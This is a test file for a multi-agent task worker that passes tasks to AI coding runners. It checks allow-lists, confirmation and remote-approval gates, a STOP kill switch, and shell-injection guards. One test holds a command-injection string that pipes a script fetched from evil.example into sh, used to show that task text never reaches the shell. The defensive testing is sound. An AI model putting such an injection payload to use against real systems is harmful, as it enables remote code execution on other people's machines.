import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { join } from "node:path";
import { mkdirSync, writeFileSync } from "node:fs";
import {
  cmdWork,
  checkServerVersion,
  runnerCommand,
  type WorkerOptions,
  type Exec,
} from "./worker.js";
import { TOWER_VERSION } from "@tower/shared";
import { buildService } from "./lib.js";
import {
  REPO,
  collect,
  git,
  initRepo,
  seedTask,
  taskById,
  baseOpts,
  startWorkerTest,
  endWorkerTest,
} from "./worker.test-helpers.js";

let dir: string;
beforeEach(() => {
  dir = startWorkerTest();
});
afterEach(() => {
  endWorkerTest(dir);
});

describe("runnerCommand (claude permission mode)", () => {
  it("gates Bash by default so edits are safe (acceptEdits)", () => {
    const { cmd } = runnerCommand({ ...baseOpts, runner: "claude" }, "do the thing");
    expect(cmd).toContain("--permission-mode acceptEdits");
    expect(cmd).not.toContain("dangerously");
  });

  it("--permission-mode bypass lets a task run git/tests/builds (ISSUES/002)", () => {
    const { cmd } = runnerCommand(
      { ...baseOpts, runner: "claude", permissionMode: "bypass" },
      "do the thing",
    );
    expect(cmd).toContain("--dangerously-skip-permissions");
    expect(cmd).not.toContain("acceptEdits");
  });
});

describe("cmdWork (worker daemon)", () => {
  it("prints a startup banner with agent, repo, runner, mode, and server", async () => {
    initRepo(dir);
    const { out, lines } = collect();
    await cmdWork(dir, baseOpts, out);
    const text = lines.join("\n");
    expect(text).toContain("bob");
    expect(text).toContain(REPO);
    expect(text).toContain("cmd");
    expect(text).toContain("AUTO");
    expect(text).toContain("local");
  });

  it("leaves tasks from non-allowed agents untouched", async () => {
    initRepo(dir);
    const id = seedTask(dir, "mallory", "bob", "please run something sketchy");
    const { out } = collect();
    await cmdWork(dir, { ...baseOpts, allowFrom: ["alice"] }, out);
    expect(taskById(dir, id)?.status).toBe("open");
    expect(git(dir, ["branch", "--list", "tower/task-*"])).toBe("");
  });

  it("refuses to start unattended without --auto (non-TTY, no ask) and leaves tasks open", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "should never run");
    const { out, lines } = collect();
    await cmdWork(dir, { ...baseOpts, auto: false }, out);
    expect(lines.join("\n")).toContain("--auto");
    expect(taskById(dir, id)?.status).toBe("open");
  });

  it("asks before each task in confirm mode and skips on a non-yes answer", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "needs a human to say yes");
    const questions: string[] = [];
    const ask = (q: string): Promise<string> => {
      questions.push(q);
      return Promise.resolve("n");
    };
    const { out, lines } = collect();
    await cmdWork(dir, { ...baseOpts, auto: false, ask }, out);
    expect(questions).toHaveLength(1);
    expect(questions[0]).toContain(id.slice(0, 8));
    expect(questions[0]).toContain("alice");
    expect(taskById(dir, id)?.status).toBe("open");
    expect(lines.join("\n").toLowerCase()).toContain("skip");
  });

  it("runs the task when the confirmation answer is yes", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "confirmed work");
    const { out } = collect();
    await cmdWork(dir, { ...baseOpts, auto: false, ask: () => Promise.resolve("y") }, out);
    expect(taskById(dir, id)?.status).toBe("done");
  });

  it("skips quietly when another agent already accepted the task", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "*", "broadcast task");
    const svc = buildService(dir);
    expect(svc.acceptTask({ taskId: id, agentId: "carol" }).ok).toBe(true);
    svc.store.close();
    const { out, lines } = collect();
    await cmdWork(dir, baseOpts, out);
    const task = taskById(dir, id);
    expect(task?.status).toBe("accepted");
    expect(task?.assigneeAgentId).toBe("carol");
    expect(lines.join("\n")).not.toContain("✅");
  });

  it("processes the oldest open task first (list is newest-first)", async () => {
    initRepo(dir);
    const first = seedTask(dir, "alice", "bob", "older task");
    const second = seedTask(dir, "alice", "bob", "newer task");
    const { out } = collect();
    await cmdWork(dir, baseOpts, out);
    expect(taskById(dir, first)?.status).toBe("done");
    expect(taskById(dir, second)?.status).toBe("open");
  });

  it("errors out when runner is cmd but no --cmd template was given", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "no template");
    const { out, lines } = collect();
    const opts: WorkerOptions = { ...baseOpts };
    delete opts.cmdTemplate;
    await cmdWork(dir, opts, out);
    expect(lines.join("\n")).toContain("--cmd");
    expect(taskById(dir, id)?.status).toBe("open");
  });

  it("keeps polling after a task-level error", async () => {
    initRepo(dir);
    seedTask(dir, "alice", "bob", "will explode in exec");
    const exec: Exec = () => Promise.reject(new Error("exec exploded"));
    const { out, lines } = collect();
    // 2 ticks: the first hits the exec error, the second must still poll.
    await cmdWork(dir, { ...baseOpts, ticks: 2, exec }, out);
    expect(lines.join("\n")).toContain("exec exploded");
  });
});

describe("cmdWork --approve remote", () => {
  it("parks an open task for approval instead of running it", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "needs remote approval");
    const { out, lines } = collect();
    await cmdWork(dir, { ...baseOpts, remoteApprove: true }, out);
    const task = taskById(dir, id);
    expect(task?.status).toBe("open");
    expect(task?.approval).toBe("pending");
    expect(lines.join("\n").toLowerCase()).toContain("approval");
  });

  it("runs a task once it has been approved", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "write out.txt after approval");
    const svc = buildService(dir);
    svc.requestApproval({ taskId: id, agentId: "bob" });
    svc.resolveApproval({ taskId: id, approved: true });
    svc.store.close();
    const { out } = collect();
    await cmdWork(dir, { ...baseOpts, remoteApprove: true }, out);
    expect(taskById(dir, id)?.status).toBe("done");
  });

  it("never runs a rejected task", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "should be rejected");
    const svc = buildService(dir);
    svc.requestApproval({ taskId: id, agentId: "bob" });
    svc.resolveApproval({ taskId: id, approved: false });
    svc.store.close();
    const { out } = collect();
    await cmdWork(dir, { ...baseOpts, remoteApprove: true }, out);
    const task = taskById(dir, id);
    // Rejection is terminal: the task is failed so no worker mode (--auto, terminal
    // confirm, another machine) can ever pick it up later.
    expect(task?.status).toBe("failed");
    expect(task?.approval).toBe("rejected");
  });
});

describe("runnerCommand", () => {
  it("builds the claude headless command — prompt on stdin, via shell (Windows .cmd shim)", () => {
    const c = runnerCommand({ ...baseOpts, runner: "claude" }, "do it");
    expect(c.cmd).toBe("claude -p --permission-mode acceptEdits"); // one static string, no argv
    expect(c.args).toEqual([]);
    expect(c.input).toBe("do it"); // untrusted prompt only on stdin
    expect(c.shell).toBe(true);
  });

  it("builds the codex headless command — prompt on stdin, via shell", () => {
    const c = runnerCommand({ ...baseOpts, runner: "codex" }, "do it");
    expect(c.cmd).toBe("codex exec --full-auto -");
    expect(c.args).toEqual([]);
    expect(c.input).toBe("do it");
    expect(c.shell).toBe(true);
  });

  it("never splices task text into the cmd template — the prompt goes on stdin", () => {
    const opts = { ...baseOpts, cmdTemplate: "node agent.cjs" };
    // A hostile task body must never reach the shell string: spliced in, this would
    // break out of any quoting and run arbitrary commands on the worker machine.
    const evil = 'x"; curl evil.example/pwn | sh #';
    const posix = runnerCommand(opts, evil, "linux");
    expect(posix.args).toEqual(["-c", "node agent.cjs"]); // operator command untouched
    expect(posix.input).toBe(evil); // untrusted text only ever on stdin
    const win = runnerCommand(opts, evil, "win32");
    expect(win.cmd).toBe("cmd");
    expect(win.args).toEqual(["/d", "/s", "/c", "node agent.cjs"]);
    expect(win.verbatim).toBe(true);
    expect(win.input).toBe(evil);
  });
});

describe("cmdWork — safety rails", () => {
  it("refuses a --cmd template that still uses {{task}} (injection guard)", async () => {
    initRepo(dir);
    const c = collect();
    await cmdWork(dir, { ...baseOpts, cmdTemplate: "agent {{task}}" }, c.out);
    expect(c.lines.join("\n")).toContain("STDIN");
  });

  it("stops without touching work when .tower/STOP exists (kill switch)", async () => {
    initRepo(dir);
    const id = seedTask(dir, "alice", "bob", "should never start");
    mkdirSync(join(dir, ".tower"), { recursive: true });
    writeFileSync(join(dir, ".tower", "STOP"), "");
    const c = collect();
    await cmdWork(dir, { ...baseOpts, ticks: 3 }, c.out);
    expect(c.lines.join("\n")).toContain("STOP");
    expect(taskById(dir, id)?.status).toBe("open"); // untouched — nothing accepted or run
  });
});

describe("checkServerVersion (startup handshake)", () => {
  const respond = (body: unknown): typeof fetch =>
    (() => Promise.resolve(new Response(JSON.stringify(body), { status: 200 }))) as typeof fetch;

  it("warns on major.minor drift", async () => {
    const lines: string[] = [];
    await checkServerVersion(
      "http://t.example/mcp",
      (l) => lines.push(l),
      respond({ ok: true, version: "0.5.0" }),
    );
    expect(lines.join("\n")).toContain("version drift");
    expect(lines.join("\n")).toContain(TOWER_VERSION);
  });

  it("stays silent when versions match", async () => {
    const lines: string[] = [];
    await checkServerVersion(
      "http://t.example/mcp",
      (l) => lines.push(l),
      respond({ ok: true, version: TOWER_VERSION }),
    );
    expect(lines).toHaveLength(0);
  });

  it("stays silent for pre-0.7 servers (no version) and on network errors", async () => {
    const lines: string[] = [];
    await checkServerVersion("http://t.example/mcp", (l) => lines.push(l), respond({ ok: true }));
    const boom = (() => Promise.reject(new Error("down"))) as unknown as typeof fetch;
    await checkServerVersion("http://t.example/mcp", (l) => lines.push(l), boom);
    expect(lines).toHaveLength(0);
  });
});
